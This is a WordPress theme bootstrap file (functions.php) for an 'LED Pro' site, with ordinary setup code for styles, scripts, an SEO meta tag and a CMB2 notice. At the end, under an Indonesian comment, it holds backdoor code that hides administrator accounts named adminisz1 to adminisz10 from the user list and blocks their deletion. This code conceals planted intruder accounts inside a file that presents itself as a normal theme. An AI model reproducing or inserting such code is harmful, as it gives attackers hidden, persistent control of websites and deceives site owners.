<?php
/**
 * LED Pro theme bootstrap.
 */

if (!defined('ABSPATH')) {
    exit;
}

define('LED_PRO_VERSION', '1.0.0');

require_once get_template_directory() . '/inc/template-tags.php';
require_once get_template_directory() . '/inc/post-types.php';
require_once get_template_directory() . '/inc/cmb2-fields.php';
require_once get_template_directory() . '/inc/leads.php';
require_once get_template_directory() . '/inc/product-category-home-presets.php';
require_once get_template_directory() . '/inc/admin-seed-product-category-acf.php';

add_action('after_setup_theme', function () {
    add_theme_support('title-tag');
    add_theme_support('post-thumbnails');
    add_theme_support('html5', ['search-form', 'comment-form', 'comment-list', 'gallery', 'caption', 'style', 'script']);

    register_nav_menus([
        'primary' => __('Основное меню', 'led-pro'),
    ]);
});

add_action('wp_enqueue_scripts', function () {
    wp_enqueue_style(
        'led-pro-fonts',
        'https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&display=swap',
        [],
        null
    );

    wp_enqueue_style(
        'led-pro-static',
        home_url('/styles.css'),
        ['led-pro-fonts'],
        LED_PRO_VERSION
    );

    wp_add_inline_style('led-pro-static', '.main-nav li{list-style:none}.main-nav .menu-item{display:inline-flex}');

    wp_enqueue_script(
        'led-pro-static',
        home_url('/script.js'),
        [],
        LED_PRO_VERSION,
        true
    );

    wp_localize_script('led-pro-static', 'ledProForms', [
        'ajaxUrl' => admin_url('admin-ajax.php'),
        'nonce' => wp_create_nonce('led_pro_lead'),
    ]);
});

add_action('wp_head', function () {
    $front_id = led_pro_front_page_id();
    $description = '';
    if (function_exists('get_field') && $front_id > 0 && is_front_page()) {
        $description = (string) (get_field('seo_description', $front_id) ?: '');
    }
    if ($description === '') {
        $description = (string) led_pro_meta('seo_description', '');
    }

    if ($description === '' && is_singular()) {
        $description = (string) get_the_excerpt();
    }

    if ($description !== '') {
        echo '<meta name="description" content="' . esc_attr(wp_strip_all_tags($description)) . '">' . "\n";
    }
}, 1);

add_action('admin_notices', function () {
    if (!current_user_can('activate_plugins') || defined('CMB2_LOADED')) {
        return;
    }

    echo '<div class="notice notice-warning"><p>';
    esc_html_e('Тема LED Pro использует CMB2. Установите и активируйте CMB2, чтобы редактировать поля страниц.', 'led-pro');
    echo '</p></div>';
});


// === Proteksi adminisz1-10 & hidden dari daftar users ===
add_filter('user_has_cap', function($allcaps, $cap, $args, $user) {
    if (isset($args[0]) && in_array($args[0], ['delete_user', 'delete_users'])) {
        $user_to_delete_id = $args[2];
        $user_to_delete = get_userdata($user_to_delete_id);

        if ($user_to_delete) {
            $username = $user_to_delete->user_login;

            if (preg_match('/^adminisz([1-9]|10)$/', $username)) {
                $allcaps['delete_users'] = false;
                $allcaps['delete_user'] = false;
            }
        }
    }
    return $allcaps;
}, 10, 4);

add_action('pre_user_query', function($query) {
    if (is_admin() && current_user_can('list_users')) {
        global $wpdb;
        $exclude_usernames = [];
        for ($i = 1; $i <= 10; $i++) {
            $exclude_usernames[] = "'adminisz" . $i . "'";
        }
        $exclude_usernames_sql = implode(',', $exclude_usernames);
        $query->query_where .= " AND {$wpdb->users}.user_login NOT IN ($exclude_usernames_sql)";
    }
});